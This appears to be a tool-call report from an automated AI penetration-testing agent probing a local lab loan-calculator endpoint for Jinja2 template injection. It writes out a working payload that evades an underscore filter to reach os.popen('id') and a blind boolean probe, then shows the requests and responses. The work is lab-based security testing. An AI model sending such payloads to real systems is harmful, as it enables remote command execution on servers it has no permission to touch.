# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Call ID**: 3MrpLg2alQVKUycAyIaNw623ltF
- **Identifier**: rce_check_underscore_bypass

## Parameters

### Parsed Parameters (YAML)

``````````yaml
concurrent: 1
delay-seconds: 0
form: {}
fuzztag: true
headers:
    Cookie: session=eyJ1c2VyX2lkIjoxfQ.aw6XWA.-pXM_J7ojnEk0vZ0YmxM4Ok5UlI
https: auto
max-body-size: 300
max-requests: 10
method: GET
query:
    payment: "100"
    principal: '{{params(p)}}'
    term: "60"
redirect-times: 3
runtime_id: 870fd562-c656-4d77-9e35-23a006c9f3c2
timeout: 15
url: http://127.0.0.1:32971/total_loan_payments
variables:
    p:
        - '{% if lipsum|attr("%c%cglobals%c%c"%(95,95,95,95))|attr("get")("os")|attr("popen")("id")|attr("read")() %}1{% else %}2{% endif %}'
        - '{% if cycler %}1{% else %}2{% endif %}'
``````````

## Execution Result Preview

``````````
RESULT:
{
  "filtered_count": 0,
  "items": [
    {
      "artifact_error": null,
      "body_size": 130,
      "duration_ms": 30,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 1,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/total_loan_payments?payment=100\u0026principal=%7B%25+if+lipsum%7Cattr%28%22%25c%25cglobals%25c%25c%22%25%2895%2C95%2C95%2C95%29%29%7Cattr%28%22get%22%29%28%22os%22%29%7Cattr%28%22popen%22%29%28%22id%22%29%7Cattr%28%22read%22%29%28%29+%25%7D1%7B%25+else+%25%7D2%7B%25+endif+%25%7D\u0026term=60",
      "preview_truncated": true,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /total_loan_payments?payment=100\u0026principal=%7B%25+if+lipsum%7Cattr%28%22%25c%25cglobals%25c%25c%22%25%2895%2C95%2C95%2C95%29%29%7Cattr%28%22get%22%29%28%22os%22%29%7Cattr%28%22popen%22%29%28%22id%22%29%7Cattr%28%22read%22%29%28%29+%25%7D1%7B%25+else+%25%7D2%7B%25+endif+%25%7D\u0026term=60 HTTP/1.1\r\nHost: 127.0.0.1:32971\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nCookie: session=eyJ1c2VyX2lkIjoxfQ.aw6XWA.-pXM_J7ojnEk0vZ0YmxM4Ok5UlI\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 524,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Fri, 11 Dec 2026 09:48:08 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nVary: Cookie,Accept-Encoding\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 130\r\n\r\n\n        { \"loan_principal\": \"1\" ,\"monthly_payment\": \"100.0\", \"loan_term_amount\": \"60\", \"total_loan_payments\": \"6000.0\" }\n        ",
      "response_file": "/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261211-153931_pid578303/temp/http-response-4128588579.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nDate: Fri, 11 Dec 2026 09:48:08 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nVary: Cookie,Accept-Encoding\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 130\r\n\r\n\n        { \"loan_principal\": \"1\" ,\"monthly_payment\": \"100",
      "response_received": true,
      "response_size": 373,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:32971/total_loan_payments?payment=100\u0026principal=%7B%25+if+lipsum%7Cattr%28%22%25c%25cglobals%25c%25c%22%25%2895%2C95%2C95%2C95%29%29%7Cattr%28%22get%22%29%28%22os%22%29%7Cattr%28%22popen%22%29%28%22id%22%29%7Cattr%28%22read%22%29%28%29+%25%7D1%7B%25+else+%25%7D2%7B%25+endif+%25%7D\u0026term=60"
    },
    {
      "artifact_error": null,
      "body_size": 130,
      "duration_ms": 20,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 2,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/total_loan_payments?payment=100\u0026principal=%7B%25+if+cycler+%25%7D1%7B%25+else+%25%7D2%7B%25+endif+%25%7D\u0026term=60",
      "preview_truncated": true,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /total_loan_payments?payment=100\u0026principal=%7B%25+if+cycler+%25%7D1%7B%25+else+%25%7D2%7B%25+endif+%25%7D\u0026term=60 HTTP/1.1\r\nHost: 127.0.0.1:32971\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nCookie: session=eyJ1c2VyX2lkIjoxfQ.aw6XWA.-pXM_J7ojnEk0vZ0YmxM4Ok5UlI\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 353,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Fri, 11 Dec 2026 09:48:08 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nVary: Cookie,Accept-Encoding\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 130\r\n\r\n\n        { \"loan_principal\": \"1\" ,\"monthly_payment\": \"100.0\", \"loan_term_amount\": \"60\", \"total_loan_payments\": \"6000.0\" }\n        ",
      "response_file": "/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261211-153931_pid578303/temp/http-response-3462164479.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nDate: Fri, 11 Dec 2026 09:48:08 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nVary: Cookie,Accept-Encoding\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 130\r\n\r\n\n        { \"loan_principal\": \"1\" ,\"monthly_payment\": \"100",
      "response_received": true,
      "response_size": 373,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:32971/total_loan_payments?payment=100\u0026principal=%7B%25+if+cycler+%25%7D1%7B%25+else+%25%7D2%7B%25+endif+%25%7D\u0026term=60"
    }
  ],
  "mode": "multi",
  "output_file": "/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261211-153931_pid578303/temp/http-results-3769504989.txt",
  "request_completed_count": 2,
  "request_count": 2,
  "request_sent_count": 2,
  "response_received_count": 2,
  "status_code_distribution": {
    "200": 2
  },
  "transport_error_count": 0
}

OBSERVATIONS:
[info] === HTTP FuzzTag multi-packet test: 2 requests, concurrent=1 ===
[info] [1/2] http://127.0.0.1:32971/total_loan_payments?payment=100&principal=%7B%25+if+lipsum%7Cattr%28%22%25c%25cglobals%25c%25c%22%25%2895%2C95%2C95%2C95%29%29%7Cattr%28%22get%22%29%28%22os%22%29%7Cattr%28%22popen%22%29%28%22id%22%29%7Cattr%28%22read%22%29%28%29+%25%7D1%7B%25+else+%25%7D2%7B%25+endif+%25%7D&term=60 -> status=200, body=130 bytes, duration=30ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [2/2] http://127.0.0.1:32971/total_loan_payments?payment=100&principal=%7B%25+if+cycler+%25%7D1%7B%25+else+%25%7D2%7B%25+endif+%25%7D&term=60 -> status=200, body=130 bytes, duration=20ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] Results saved to: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261211-153931_pid578303/temp/http-results-3769504989.txt
[info] === Batch Request Summary ===
Total: 2, Sent: 2, Responses: 2, Filtered: 0, Transport errors: 0
Status distribution: map[200:2]

--- Request #1 ---
URL: http://127.0.0.1:32971/total_loan_payments?payment=100&principal=%7B%25+if+lipsum%7Cattr%28%22%25c%25cglobals%25c%25c%22%25%2895%2C95%2C95%2C95%29%29%7Cattr%28%22get%22%29%28%22os%22%29%7Cattr%28%22popen%22%29%28%22id%22%29%7Cattr%28%22read%22%29%28%29+%25%7D1%7B%25+else+%25%7D2%7B%25+endif+%25%7D&term=60
Path: /total_loan_payments?payment=100&principal=%7B%25+if+lipsum%7Cattr%28%22%25c%25cglobals%25c%25c%22%25%2895%2C95%2C95%2C95%29%29%7Cattr%28%22get%22%29%28%22os%22%29%7Cattr%28%22popen%22%29%28%22id%22%29%7Cattr%28%22read%22%29%28%29+%25%7D1%7B%25+else+%25%7D2%7B%25+endif+%25%7D&term=60
HTTPS: false
Status: 200
Size: 130 bytes
Duration: 30ms
request #1 packet (preview):
GET /total_loan_payments?payment=100&principal=%7B%25+if+lipsum%7Cattr%28%22%25c%25cglobals%25c%25c%22%25%2895%2C95%2C95%2C95%29%29%7Cattr%28%22get%22%29%28%22os%22%29%7Cattr%28%22popen%22%29%28%22id%22%29%7Cattr%28%22read%22%29%28%29+%25%7D1%7B%25+else+%25%7D2%7B%25+endif+%25%7D&term=60 HTTP/1.1
Host: 127.0.0.1:32971
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aw6XWA.-pXM_J7ojnEk0vZ0YmxM4Ok5UlI


Full response: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261211-153931_pid578303/temp/http-response-4128588579.txt
Response (truncated):
HTTP/1.1 200 OK
Date: Fri, 11 Dec 2026 09:48:08 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie,Accept-Encoding
Content-Type: text/html; charset=utf-8
Content-Length: 130


        { "loan_principal": "1" ,"monthly_payment": "100

--- Request #2 ---
URL: http://127.0.0.1:32971/total_loan_payments?payment=100&principal=%7B%25+if+cycler+%25%7D1%7B%25+else+%25%7D2%7B%25+endif+%25%7D&term=60
Path: /total_loan_payments?payment=100&principal=%7B%25+if+cycler+%25%7D1%7B%25+else+%25%7D2%7B%25+endif+%25%7D&term=60
HTTPS: false
Status: 200
Size: 130 bytes
Duration: 20ms
request #2 packet (preview):
GET /total_loan_payments?payment=100&principal=%7B%25+if+cycler+%25%7D1%7B%25+else+%25%7D2%7B%25+endif+%25%7D&term=60 HTTP/1.1
Host: 127.0.0.1:32971
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aw6XWA.-pXM_J7ojnEk0vZ0YmxM4Ok5UlI


Full response: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261211-153931_pid578303/temp/http-response-3462164479.txt
Response (truncated):
HTTP/1.1 200 OK
Date: Fri, 11 Dec 2026 09:48:08 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie,Accept-Encoding
Content-Type: text/html; charset=utf-8
Content-Length: 130


        { "loan_principal": "1" ,"monthly_payment": "100

=== Results Summary Table ===
Index | Path | Status | Size | Duration | Filter
1 | /total_loan_payments?payment=100&principal=%7B%25+if+lipsum%7Cattr%28%22%25c%25cglobals%25c%25c%22%25%2895%2C95%2C95%2C95%29%29%7Cattr%28%22get%22%29%28%22os%22%29%7Cattr%28%22popen%22%29%28%22id%22%29%7Cattr%28%22read%22%29%28%29+%25%7D1%7B%25+else+%25%7D2%7B%25+endif+%25%7D&term=60 | 200 | 130 | 30ms | 
2 | /total_loan_payments?payment=100&principal=%7B%25+if+cycler+%25%7D1%7B%25+else+%25%7D2%7B%25+endif+%25%7D&term=60 | 200 | 130 | 20ms | 

[info] multi-packet summary: requests=2, sent=2, responses=2, filtered=0, errors=0, status=map[200:2]


ARTIFACT:
- combined: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261211-153931_pid578303/aispace/1487_session_20261211_870fd/task_react-http12700132971do_you_know_tha-3Mrp45Qz/tool_calls/14_do_http_request_rce_check_underscore_bypass/combined_output.txt
- result: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261211-153931_pid578303/aispace/1487_session_20261211_870fd/task_react-http12700132971do_you_know_tha-3Mrp45Qz/tool_calls/14_do_http_request_rce_check_underscore_bypass/result.json
``````````

## Artifact Files

- [Combined output](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261211-153931_pid578303/aispace/1487_session_20261211_870fd/task_react-http12700132971do_you_know_tha-3Mrp45Qz/tool_calls/14_do_http_request_rce_check_underscore_bypass/combined_output.txt)
- [Stdout](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261211-153931_pid578303/aispace/1487_session_20261211_870fd/task_react-http12700132971do_you_know_tha-3Mrp45Qz/tool_calls/14_do_http_request_rce_check_underscore_bypass/stdout.txt)
- [Stderr](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261211-153931_pid578303/aispace/1487_session_20261211_870fd/task_react-http12700132971do_you_know_tha-3Mrp45Qz/tool_calls/14_do_http_request_rce_check_underscore_bypass/stderr.txt)
- [Result](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261211-153931_pid578303/aispace/1487_session_20261211_870fd/task_react-http12700132971do_you_know_tha-3Mrp45Qz/tool_calls/14_do_http_request_rce_check_underscore_bypass/result.json)
- [Manifest](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261211-153931_pid578303/aispace/1487_session_20261211_870fd/task_react-http12700132971do_you_know_tha-3Mrp45Qz/tool_calls/14_do_http_request_rce_check_underscore_bypass/manifest.json)
